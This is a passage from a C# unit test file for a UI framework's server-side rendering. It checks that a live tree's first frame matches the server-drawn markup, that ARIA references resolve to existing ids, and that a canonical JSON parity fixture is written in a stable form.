            + "with EQ_UPDATE_PARITY_FIXTURE=1 once the twin agrees");
    }

    /// <summary>
    /// A FRAME OF A LIVE TREE lowers the tree the server draws. <see cref="MarkupHost"/> lowers each
    /// component from what its position built rather than building it again, which is what a host that
    /// draws more than once needs: a component test, and the server's owner of a request, whose prefetch
    /// rounds are frames. Its first frame must be the markup <see cref="WebRealizer.Lower(VisualNode, IAppTheme, TypeScale?, StyleSink?, Density, ComponentBoundary?)"/> writes,
    /// byte for byte, at every size class: an arm the element does not hold lowers as it always did.
    /// The markup is compared whole, not canonically, so attribute order counts.
    /// <para>
    /// Hydration's unmeasured mark included. It says a component built on widths nobody measured, and
    /// in a frame the owner built every component before any lowered, so the host's measurer notes
    /// which build asked and the lowering reads it there: a case whose mark lands on another element,
    /// or on none, fails here.
    /// </para>
    /// </summary>
    [Fact]
    public void TheFirstFrameOfALiveTree_LowersTheMarkupTheServerWrites()
    {
        var previousCulture = CultureInfo.CurrentCulture;
        var previousUiCulture = CultureInfo.CurrentUICulture;
        CultureInfo.CurrentCulture = new CultureInfo("en-US");
        CultureInfo.CurrentUICulture = new CultureInfo("en-US");
        try
        {
            var marked = 0;
            // Two constructions of every case: the server's lowering builds the one it is handed,
            // and the frame must start from instances nobody built.
            foreach (var ((name, drawnOnce, _), (_, framed, _)) in Cases().Zip(Cases()))
            {
                // Both atomized, as the server lowers either: the one drawn once with no frame at all.
                var once = HtmlRenderer.RenderNode(WebRealizer.Lower(drawnOnce, Theme, TypeScale.None, new StyleSink()).Render());

                var host = new MarkupHost(Theme);
                host.Build(framed);
                var frame = HtmlRenderer.RenderNode(host.Lower(new RenderChannels(Theme)).Render());
                host.EndFrame();
                host.Owner.UnmountAll();

                frame.Should().Be(once, $"the first frame of \"{name}\" is what the server draws");
                if (once.Contains($"data-{WebLoweringVisitor.UnmeasuredMark}", StringComparison.Ordinal)) marked++;
            }

            marked.Should().BePositive("a case built on widths nobody measured carries the mark, so the comparison covers it");
        }
        finally
        {
            CultureInfo.CurrentCulture = previousCulture;
            CultureInfo.CurrentUICulture = previousUiCulture;
        }
    }

    /// <summary>Every frame of a case: the lowering, then the lowering after each press. Lowering
    /// goes through a STYLE SINK, which is the path SSR takes — declarations become atomic classes
    /// instead of inline style, and the client always atomizes, so lowering without one would
    /// compare two representations of the same styling and call it a divergence, while hiding the
    /// thing that matters, which is the class HASH agreeing. A case lowered in a language is lowered
    /// inside a render whose channels carry the language's link policy, as the server lowers it.</summary>
    private static IEnumerable<HtmlNode> Frames(VisualNode node, int[] presses, Func<string, string>? linkPolicy)
    {
        HtmlElement Lower()
        {
            if (linkPolicy is null) return WebRealizer.Lower(node, Theme, TypeScale.None, new StyleSink());
            var channels = new RenderChannels(Theme, linkPolicy: linkPolicy);
            var lowered = MarkupHost.DrawOnce(node, Theme, TypeScale.None, channels);
            // A render declares its paint servers beside the page, where the twin writes them inline:
            // a case in a language compares its links, so it paints with none.
            channels.Gradients.IsEmpty.Should().BeTrue("a case lowered in a language paints with no gradient");
            return lowered;
        }

        var frame = Lower().Render();
        ReferencesResolve(frame);
        yield return frame;
        foreach (var index in presses)
        {
            var handlers = ClickHandlers(frame).ToList();
            handlers.Count.Should().BeGreaterThan(index,
                "a case presses the click handler at an index the lowered tree has");
            // A click handler IS an Action (HtmlElement.OnClick, Pressable.OnPressed), so call it.
            // DynamicInvoke stays as the fallback for a shape nobody has emitted yet, and the cast
            // failing is worth more than reflection quietly accepting anything.
            if (handlers[index] is Action press) press();
            else handlers[index].DynamicInvoke();
            frame = Lower().Render();
            ReferencesResolve(frame);
            yield return frame;
        }
    }

    /// <summary>An attribute's value as the two sides are compared by it.</summary>
    private static string Normalize(string attribute, string value)
    {
        // CLASS is compared as a SET. Attribute order does not enter the CSS cascade — the
        // stylesheet's does — so a class list in another order is the same styling, and the two
        // sides do build it in another order (C# puts `eq-anchor-scrim` before the atomised
        // declarations; the twin appends it). What carries meaning is WHICH classes are there,
        // because each one is a hash of a declaration, and that is pinned.
        if (attribute == "class")
            value = string.Join(' ', value.Split(' ', StringSplitOptions.RemoveEmptyEntries)
                .OrderBy(name => name, StringComparer.Ordinal));
        return value;
    }

    /// <summary>Every ARIA reference in the tree points at an id the tree HAS. A dangling
    /// `aria-activedescendant` reads to a screen reader as no focus at all, and the attribute pins
    /// it against itself, so nothing that compares attribute values can see it.</summary>
    private static void ReferencesResolve(HtmlNode root)
    {
        var ids = new HashSet<string>();
        var references = new List<(string Attribute, string Value)>();
        Walk(root);
        foreach (var (attribute, value) in references)
            foreach (var target in value.Split(' ', StringSplitOptions.RemoveEmptyEntries))
                ids.Should().Contain(target, $"{attribute} must name an element the tree has");
        return;

        void Walk(HtmlNode node)
        {
            // An id is one element's: a second one makes every reference resolve to the first, so a reader in a
            // second table heard the first table's cells (#1115).
            if (node.Attributes.TryGetValue("id", out var id) && id is not null)
                ids.Add(id).Should().BeTrue($"the id {id} must be one element's, or what names it reaches the first");
            foreach (var name in new[] { "aria-activedescendant", "aria-controls", "aria-labelledby",
                         "aria-describedby", "aria-owns" })
                if (node.Attributes.TryGetValue(name, out var value) && value is not null)
                    references.Add((name, value));
            foreach (var child in node.Children) Walk(child);
        }
    }

    /// <summary>Every click handler in the tree, in DOCUMENT order — the order the twin walks too,
    /// so an index means the same control on both sides.</summary>
    private static IEnumerable<Delegate> ClickHandlers(HtmlNode node)
    {
        foreach (var pair in node.Events.Where(e => e.Key is "click" or "onclick")) yield return pair.Value;
        foreach (var child in node.Children)
            foreach (var handler in ClickHandlers(child)) yield return handler;
    }

    /// <summary>A lowered node as canonical JSON: attributes and event NAMES sorted, absent things
    /// absent. Events cross as names alone — a delegate and a closure cannot be compared, but
    /// whether the twin still HAS the handler is exactly what tends to go missing.</summary>
    private static JsonObject Canonical(HtmlNode node)
    {
        var attributes = new JsonObject();
        foreach (var pair in node.Attributes.OrderBy(a => a.Key, StringComparer.Ordinal))
            // The server's note to hydration that it laid a subtree out on text it could not measure
            // (WebLoweringVisitor.UnmeasuredMark) is the server's alone: the browser measures, so its
            // lowering has nothing to say there, and the client-only keys the twin drops are the mirror.
            if (pair.Value is not null && pair.Key != "data-" + WebLoweringVisitor.UnmeasuredMark)
                attributes[pair.Key] = JsonValue.Text(Normalize(pair.Key, pair.Value));

        var result = new JsonObject { ["tag"] = JsonValue.Text(node.Tag) };
        if (node.Key is not null) result["key"] = JsonValue.Text(node.Key);
        if (node.TextContent is not null) result["text"] = JsonValue.Text(node.TextContent);
        result["attrs"] = attributes;
        result["events"] = JsonValue.List(node.Events.Keys.OrderBy(k => k, StringComparer.Ordinal)
            .Select(JsonValue.Text));
        result["children"] = JsonValue.List(node.Children.Select(Canonical));
        return result;
    }

    private static string FixturePath([CallerFilePath] string sourcePath = "")
    {
        var repoRoot = Path.GetFullPath(Path.Combine(Path.GetDirectoryName(sourcePath)!, "..", ".."));
        return Path.Combine(repoRoot, "src", "eQuantic.UI.Runtime", "src", "shared",
            "component-parity.fixture.json");
    }

    /// <summary>
    /// The smallest JSON writer that gives the fixture a STABLE, diffable shape: two-space indent,
    /// entries in insertion order, one trailing newline. It is byte-compared against the committed
    /// file by this side only — the twin imports the fixture as parsed JSON, so escaping choices
    /// (System.Text.Json escapes more than JSON.stringify does) change how it READS, never whether
    /// the two sides agree.
    /// </summary>
    private abstract class JsonValue
    {
        public static JsonValue Text(string value) => new JsonText(value);
        public static JsonValue List(IEnumerable<JsonValue> items) => new JsonList(items.ToList());
        public abstract void Write(StringBuilder builder, int indent);

        public string ToJson()
        {
            var builder = new StringBuilder();
            Write(builder, 0);
            builder.Append('\n');
            return builder.ToString();
        }

        protected static void Newline(StringBuilder builder, int indent) =>
            builder.Append('\n').Append(' ', indent * 2);
    }

    private sealed class JsonText(string value) : JsonValue
    {
        public override void Write(StringBuilder builder, int indent) =>
            builder.Append(JsonSerializer.Serialize(value));
    }

    private sealed class JsonList(List<JsonValue> items) : JsonValue
    {
        public override void Write(StringBuilder builder, int indent)
        {
            if (items.Count == 0) { builder.Append("[]"); return; }
            builder.Append('[');
            for (var i = 0; i < items.Count; i++)
            {
                if (i > 0) builder.Append(',');
                Newline(builder, indent + 1);
                items[i].Write(builder, indent + 1);
            }
            Newline(builder, indent);
            builder.Append(']');
        }
    }

    private sealed class JsonObject : JsonValue
    {
        private readonly List<(string Key, JsonValue Value)> _entries = [];

        /// <summary>Appends, and REFUSES a repeat: two entries under one key is duplicate keys in
        /// the output, which is not canonical and which a reader would never see. For the case
        /// names it means a copy-pasted name fails here instead of quietly covering nine
        /// components while claiming ten.</summary>
        public JsonValue this[string key]
        {
            set
            {
                if (_entries.Any(entry => entry.Key == key))
                    throw new InvalidOperationException($"duplicate key '{key}' in the parity fixture");
                _entries.Add((key, value));
            }
        }

        public override void Write(StringBuilder builder, int indent)
        {
            if (_entries.Count == 0) { builder.Append("{}"); return; }
            builder.Append('{');
            for (var i = 0; i < _entries.Count; i++)
            {
                if (i > 0) builder.Append(',');
                Newline(builder, indent + 1);
                builder.Append(JsonSerializer.Serialize(_entries[i].Key)).Append(": ");
                _entries[i].Value.Write(builder, indent + 1);
            }
            Newline(builder, indent);
            builder.Append('}');
        }
    }
}
